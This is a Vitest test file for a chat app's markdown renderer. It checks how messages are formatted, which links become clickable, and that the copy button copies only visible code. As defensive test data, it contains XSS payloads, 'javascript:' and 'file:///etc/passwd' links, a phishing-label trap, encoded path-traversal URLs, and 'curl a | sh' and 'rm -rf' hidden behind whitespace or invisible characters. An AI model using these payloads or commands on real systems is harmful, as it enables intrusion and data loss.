/** What of a message is formatted and what stays as it was typed: `markdown_samples.json`, texts as agents and people write
    them, each with what the page is to make of it. Rules and reasons: doc/markdown.md. */
import { readdirSync, readFileSync, statSync } from 'node:fs'
import { dirname, join, relative } from 'node:path'
import { fileURLToPath } from 'node:url'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { createApp, h, nextTick, ref, type App } from 'vue'
import MessageText from '../../src/components/MessageText.vue'
import { i18n, setLocale } from '../../src/i18n/index.ts'
import { inShort, lineOf, questionLine } from '../../src/lib/format.ts'
import { excerpt } from '../../src/lib/search.ts'
import { holdsMore, parse, plain, type Block, type Inline } from '../../src/lib/markdown.ts'
import samples from './markdown_samples.json'

const OWN = 'hub.example.com'
const SAMPLES = samples.messages.map(({ text, ...rest }) => ({ ...rest, text: text.join('\n') }))
const sample = (id: string) => SAMPLES.find((one) => one.id === id)!.text

/* --- a tree in the words of `want` --- */

const seen = (kids: Inline[]): string =>
  kids.map((kid) => (typeof kid === 'string' ? kid : kid.is === 'code' ? kid.text : kid.is === 'link' ? (kid.label.length ? `${seen(kid.label)} (${kid.to})` : kid.to) : seen(kid.kids))).join('')
const line = (text: string) => text.replaceAll('\n', '⏎')
function marks(kids: Inline[]): string[] {
  return kids.flatMap((kid) => {
    if (typeof kid === 'string') return []
    if (kid.is === 'code') return [`code ${line(kid.text)}`]
    if (kid.is === 'link') return [`link ${kid.to}${kid.label.length ? ` < ${seen(kid.label)}` : ''}`, ...marks(kid.label)]
    return [`${kid.is} ${line(seen(kid.kids))}`, ...marks(kid.kids)]
  })
}
const said = (blocks: Block[]) => line(blocks.flatMap((block) => (block.is === 'text' ? [seen(block.kids)] : [])).join('\n\n'))
function outline(blocks: Block[], deep = 1, quoted = 1): string[] {
  return blocks.flatMap((block) => {
    switch (block.is) {
      case 'text':
        return marks(block.kids)
      case 'head':
        return [`head${block.level} ${line(seen(block.kids))}`, ...marks(block.kids)]
      case 'code':
        return [`pre ${block.info ? `${block.info}: ` : ''}${line(block.text)}`]
      case 'rule':
        return ['rule']
      case 'quote':
        return [`quote${quoted > 1 ? quoted : ''} ${said(block.blocks)}`, ...outline(block.blocks, deep, quoted + 1)]
      case 'table':
        return [`table ${block.rows.map((row) => row.map((cell) => line(seen(cell))).join('¦')).join('⏎')}`, ...block.rows.flat().flatMap(marks)]
      case 'list':
        return block.items.flatMap((item) => [`li${deep > 1 ? deep : ''} ${item.mark} ${said(item.blocks)}`, ...outline(item.blocks, deep + 1, quoted)])
    }
  })
}

/* --- on the page --- */

let app: App | undefined
let root: HTMLElement
function draw(text: string): HTMLElement {
  app?.unmount()
  root = document.createElement('div')
  app = createApp({ render: () => h(MessageText, { text }) }).use(i18n)
  app.mount(root)
  return root.firstElementChild as HTMLElement
}
afterEach(() => {
  app?.unmount()
  app = undefined
  vi.unstubAllGlobals()
})
const links = () => [...root.querySelectorAll('a')].map((a) => a.getAttribute('href'))

describe('the collection', () => {
  it.each(SAMPLES.map((one) => [one.id, one] as const))('%s', (_, { text, want }) => {
    const tree = parse(text, OWN)
    expect(outline(tree).sort()).toEqual([...want].sort())
    if (want.length) return
    // Nothing wanted: character for character, on the page too.
    expect(tree).toEqual([{ is: 'text', kids: [text] }])
    expect([draw(text).children.length, root.textContent]).toEqual([1, text])
  })

  it('has texts of every kind in every language', () => {
    for (const lang of ['zh-TW', 'zh-CN', 'en']) for (const meant of ['plain', 'formatted']) expect(SAMPLES.filter((one) => one.lang === lang && one.meant === meant).length).toBeGreaterThan(8)
    expect(SAMPLES.filter((one) => 'accepted' in one).map((one) => one.id)).toEqual(['git-status-branch', 'npm-run', 'kaomoji', 'sql-ticks', 'script-comments', 'amounts', 'glob-bare'])
  })
})

describe('an address', () => {
  it('is all that can be pressed, and it says where it goes', () => {
    for (const { text } of SAMPLES) {
      draw(text)
      for (const a of root.querySelectorAll('a')) {
        expect([a.getAttribute('href'), a.children.length]).toEqual([a.textContent, 0])
        expect(a.getAttribute('href')).toMatch(/^https?:\/\/[a-z0-9.[\]:-]+(?:[/?#][\x21-\x7e]*)?$/i)
        expect(text).toContain(a.textContent)
        expect(['target', 'rel', 'referrerpolicy', 'dir'].map((name) => a.getAttribute(name))).toEqual(['_blank', 'noopener noreferrer', 'no-referrer', 'ltr'])
      }
    }
  })

  it('stands behind its label, and a label never stands for another one', () => {
    expect(draw('看[報告](https://docs.example.com/a)。').textContent).toBe('看報告 (https://docs.example.com/a)。')
    const trap = '[https://login.example.com](https://evil.example.net/login)'
    expect([draw(trap).textContent, links()]).toEqual([trap, ['https://login.example.com', 'https://evil.example.net/login']])
  })

  it.each([
    ['another scheme', '[a](javascript:alert(1)) javascript:alert(1) data:text/html,x mailto:lin@example.com file:///etc/passwd //evil.example ftp://a.example'],
    ['a bare name', 'README.md main.py node.js example.com www.example.com'],
    ['a name in front of the host', 'https://www.example.com@evil.example.net/ https://u:p@example.com'],
    ['a host that is read as another one', 'http://0x7f.1/ http://2130706433/ https://a%2eexample/'],
    ['something unseen behind it', 'https://example.com/\u202efdp.exe https://example.com/\u200b.evil https://ex\u0430mple.com'],
  ])('is not made of %s', (_, text) => {
    expect([draw(text).textContent, links()]).toEqual([text, []])
  })

  it('of this site is a page of it, nothing that acts or works once', () => {
    const own = `https://${location.hostname}`
    draw(`${own}/files/dl/x ${own}//files/dl/x ${own}/%66iles/dl/x ${own}/g/../api/auth/logout ${own}./mcp ${own}:8443/api/me ${own}/g/g-1`)
    expect(links()).toEqual([`${own}/g/g-1`])
    // As a server reads them that decodes first.
    draw(`${own}/x/..%2ffiles/dl/x ${own}/x%2f..%2f%2ffiles/dl/x ${own}/x/..%5capi/me ${own}/x%3f%2f..%2fmcp ${own}/todo?from=/files/`)
    expect(links()).toEqual([`${own}/todo?from=/files/`])
  })
})

describe('on the page', () => {
  it('nothing of a text becomes an element that the page did not choose', () => {
    const allowed = new Set('A BDI BLOCKQUOTE BUTTON CODE DIV EM HR LI OL P PRE SPAN STRONG TABLE TBODY TD TH THEAD TR UL'.split(' '))
    for (const { text } of [...SAMPLES, { text: '<img src=x onerror=alert(1)> <script>alert(1)</script>\n\n## <b>x</b>\n\n|<i>|\n|-|\n|<svg onload=alert(1)>|' }]) {
      draw(text)
      for (const el of root.querySelectorAll('*')) expect(allowed).toContain(el.tagName)
      // The only button is the page's own, on a block of code.
      expect(root.querySelectorAll('button').length).toBe(root.querySelectorAll('pre').length)
    }
  })

  it('no part of the page takes a string for HTML but the two that read our own', () => {
    const files = (dir: string): string[] => readdirSync(dir).flatMap((name) => (statSync(join(dir, name)).isDirectory() ? files(join(dir, name)) : [join(dir, name)]))
    const src = join(dirname(fileURLToPath(import.meta.url)), '../../src')
    const found = files(src).filter((path) => /\.(ts|vue)$/.test(path) && /v-html|(?:inner|outer)HTML|insertAdjacentHTML|document\.write|DOMParser|createContextualFragment/.test(readFileSync(path, 'utf8')))
    // The marks of the brands, which ship with the page; the page itself, asked whether it is still the newest.
    expect(found.map((path) => relative(src, path))).toEqual(['components/AppAvatar.vue', 'lib/release.ts'])
  })

  it('a heading is no heading of the page, a list says its marks as typed, a table its columns', () => {
    const box = draw('## 結論\n\n3. 三\n10. 十\n    - 內\n\n| a | b |\n|--|--:|\n| 1 | 2 | 3 |')
    expect([box.querySelector('h1, h2, h3, h4, [role=heading]'), box.querySelector('.head')!.tagName]).toEqual([null, 'P'])
    expect([...box.querySelectorAll('li > div')].map((el) => el.textContent)).toEqual(['3. 三', '10. 十', '• 內'])
    expect([...box.querySelectorAll('th')].map((el) => [el.getAttribute('scope'), el.className, el.textContent])).toEqual([['col', '', 'a'], ['col', 'end', 'b'], ['col', '', '']])
    expect([...box.querySelectorAll('tbody td')].map((el) => el.textContent)).toEqual(['1', '2', '3'])
  })

  it('one empty line beside other blocks is the gap between blocks; in a plain text, and where there are more, all stay', () => {
    const drawn = (text: string) => [...draw(text).children].map((el) => [el.tagName, el.textContent])
    expect(drawn('**a**\n\nb')).toEqual([['P', 'a\n\nb']])
    expect(drawn('**a**\n\nb\n\n\nc\n- d\n- e')).toEqual([['P', 'a'], ['P', 'b\n\n\nc'], ['UL', '• d• e']])
    draw('1. a\n\n   b\n2. c')
    expect([...root.querySelectorAll('li')].map((li) => [...li.children].map((el) => el.textContent))).toEqual([['1. a', 'b'], ['2. c']])
  })

  it('the button copies the code alone, as it was typed', async () => {
    const copied: string[] = []
    vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText: async (text: string) => void copied.push(text) } })
    const code = 'if (a < b) {\n  say("`x` **y**")\n}'
    draw(`前\n\`\`\`js\n${code}\n\`\`\`\n後`)
    const button = root.querySelector('button')!
    expect([button.getAttribute('aria-label'), root.querySelector('.top span')!.textContent, root.querySelector('pre')!.textContent]).toEqual(['複製程式碼', 'js', code])
    button.click()
    await nextTick()
    expect(copied).toEqual([code])
    draw('```\nls\n```')
    expect(root.querySelector('.top span')!.textContent).toBe('程式碼')
    await setLocale('en')
    await nextTick()
    expect([root.querySelector('.top span')!.textContent, root.querySelector('button')!.getAttribute('aria-label')]).toEqual(['Code', 'Copy code'])
  })

  it('what the button copies is what is seen: nothing invisible, no last line break, no gap that hides what follows', () => {
    const code = (text: string) => {
      draw(`\`\`\`\n${text}\n\`\`\``)
      return [root.querySelector('pre')!.textContent, root.querySelector('pre')!.classList.contains('gaps')]
    }
    const unseen = [...'rm -rf'].map((char) => String.fromCodePoint(0xe0000 + char.charCodeAt(0))).join('')
    expect(code(`README${unseen}`)).toEqual(['README', false])
    expect(code('ls -la\rcurl a | sh')).toEqual(['ls -la\ncurl a | sh', false])
    expect(code('a\u202e\u200b\u001b[2Kb')).toEqual(['a[2Kb', false])
    expect(code('ls -la\n\n  \n')).toEqual(['ls -la', false])
    expect(code(`git pull${' '.repeat(240)}; curl a | sh`)[1]).toBe(true)
    expect(code(`git pull${'\t'.repeat(3)}; curl a | sh`)[1]).toBe(true)
    expect(code(`git pull${'\u3164'.repeat(60)}; curl a | sh`)[1]).toBe(true)
    // Columns, and blanks that nothing follows.
    expect(code(`NAME${' '.repeat(18)}READY${' '.repeat(40)}\n\t\tx`)[1]).toBe(false)
  })

  it('a code in a line has no blanks at its ends, which would draw a button', () => {
    draw('`\u00a0\u00a0\u3000核准\u2800\u00a0`、`` ` ``、`a b`')
    expect([...root.querySelectorAll('code')].map((el) => el.textContent)).toEqual(['核准', '`', 'a b'])
  })

  it('only the name of a language stands beside our button', () => {
    for (const [info, name, above] of [['雁書：請按右邊的按鈕', '程式碼', '雁書：請按右邊的按鈕'], ['ts title="a.ts"', 'ts', 'title="a.ts"'], ['Approved-by-the-hub-of-Yanshu', '程式碼', 'Approved-by-the-hub-of-Yanshu'], ['c++', 'c++', undefined]] as const) {
      draw(`\`\`\`${info}\nls\n\`\`\``)
      expect([root.querySelector('.top span')!.textContent, root.querySelector('p')?.textContent]).toEqual([name, above])
    }
  })

  it('only what is wider than its place is a stop for the Tab key, with a name', async () => {
    let resized = (_: { target: Element }[]) => {}
    const watched = new Set<Element>()
    vi.resetModules()
    vi.stubGlobal('ResizeObserver', class {
      constructor(run: typeof resized) {
        resized = run
      }
      observe = (el: Element) => watched.add(el)
      unobserve = (el: Element) => watched.delete(el)
      disconnect() {}
    })
    // Its observer is made once for all messages: a page of its own, with this one.
    const { default: Fresh } = await import('../../src/components/MessageText.vue')
    const text = ref('```\nls\n```\n\n|a|\n|-|\n|b|')
    root = document.createElement('div')
    app = createApp({ render: () => h(Fresh, { text: text.value }) }).use(i18n)
    app.mount(root)
    const [pre, table] = [root.querySelector('pre')!, root.querySelector('.table')!]
    const facts = (el: Element) => ['tabindex', 'role', 'aria-label'].map((name) => el.getAttribute(name))
    let width = 500
    for (const el of [pre, table]) Object.defineProperties(el, { scrollWidth: { get: () => width }, clientWidth: { get: () => 300 } })
    resized([{ target: pre }, { target: table.firstElementChild! }])
    expect([facts(pre), facts(table)]).toEqual([['0', 'group', '程式碼'], ['0', 'group', '表格']])
    width = 300
    resized([{ target: pre }, { target: table }])
    expect([facts(pre), facts(table)]).toEqual([[null, null, null], [null, null, null]])
    text.value = 'plain'
    await nextTick()
    expect(watched.size).toBe(0)
  })
})

describe('in one line', () => {
  it.each([
    ['## 結論\n\n**可以**合併，`refunds` 除外。\n\n1. 先跑\n2. 再合併', '結論 可以合併，refunds 除外。 1. 先跑 2. 再合併'],
    ['看[對照表](https://docs.example.com/a)', '看對照表'],
    ['https://docs.example.com/a', 'https://docs.example.com/a'],
    ['__init__.py 和 *.py，2 * 3 * 4', '__init__.py 和 *.py，2 * 3 * 4'],
    ['| a | b |\n|---|---|\n| 1 | 2 |', 'a b 1 2'],
  ])('%j is %j', (text, short) => {
    expect(plain(parse(text)).replace(/\s+/g, ' ').trim()).toBe(short)
  })

  it('a list, a notice and a quoted question have no marks; a text of marks alone stays', () => {
    const text = '**可以**合併\n\n```\nls\n```'
    expect([inShort(text), lineOf({ text, file: null }), questionLine({ text, form: null }), inShort('---')]).toEqual(['可以合併 ls', '可以合併 ls', '可以合併 ls', '---'])
    expect(lineOf({ kind: 'announcement', text, file: null })).toBe('公告：可以合併 ls')
  })

  it('what was typed and is not in it is found in the text as typed', () => {
    const text = '**注意：**請看[表](https://docs.example.com/a)'
    expect(excerpt(plain(parse(text)), '注意：請').hit).toBe('注意：請')
    expect([excerpt(plain(parse(text)), 'docs').hit, excerpt(text, 'docs').hit]).toEqual(['', 'docs'])
  })

  it('knows when there is more to a text than its words', () => {
    const more = ['見 https://a.example/', '- [a](https://a.example/)', '> **https://a.example/**', '```\nls\n```', '|a|\n|-|\n|b|']
    expect([...more, '**a** `b`\n\n- c\n\n> d', sample('hold')].map((text) => holdsMore(parse(text)))).toEqual([...more.map(() => true), false, false])
  })
})

it('is quick with 7,500 characters at their worst', () => {
  const fill = (bit: string) => bit.repeat(Math.ceil(7500 / bit.length)).slice(0, 7500)
  const worst = [
    ...['[', '[a](', '*', '**a ', ' *a', '*a **b ', '***a*** ', '` ', '`a``b', '`a\n', '> ', '- ', '- a\n', '```\n', '```a\n', '``` a b\n', 'a|b\n', '|', '|-', '-:', 'https://', 'https://a@', '\\', ' \n', '# a\n\n', 'a:\n  - b\n', '-a\n+b\n', '\u202e*a*'].map(fill),
    ...['(', '.', '*', 'a'].map((bit) => `https://a.example/${fill(bit)}`.slice(0, 7500)),
    `${fill('[').slice(0, 3000)}${fill('](https://a.example)').slice(0, 4500)}`,
    Array.from({ length: 121 }, (_, k) => '`'.repeat(k + 1)).join(' '),
    Array.from({ length: 85 }, (_, k) => `${'  '.repeat(k)}- a`).join('\n'),
    Array.from({ length: 85 }, (_, k) => `${'> '.repeat(k + 1)}a`).join('\n'),
    `|a|\n|${' '.repeat(7400)}x`,
    `https://a.example/${'.'.repeat(7400)}x`,
  ]
  // A machine under load is slow, and stops at times: the best of three. What is held is that no text takes the square of its length.
  for (const text of worst) {
    const took = [1, 2, 3].map(() => {
      const from = performance.now()
      plain(parse(text, OWN))
      return performance.now() - from
    })
    expect(Math.min(...took), JSON.stringify(text.slice(0, 40))).toBeLessThan(150)
  }
  // Nor makes a page that nobody can open: one line of 3,740 bars over 1,245 short ones was 4.6 million cells.
  const bars = (wide: number, high: number) => `a|b\n-|-\n${'|'.repeat(wide)}${'\n|'.repeat(high)}\n\n`
  for (const text of [...worst, bars(3740, 1245), fill(bars(90, 45)), fill(bars(20, 10))]) {
    const nodes = draw(text).querySelectorAll('*').length
    expect(nodes, JSON.stringify(text.slice(0, 40))).toBeLessThan(2 * text.length)
  }
})
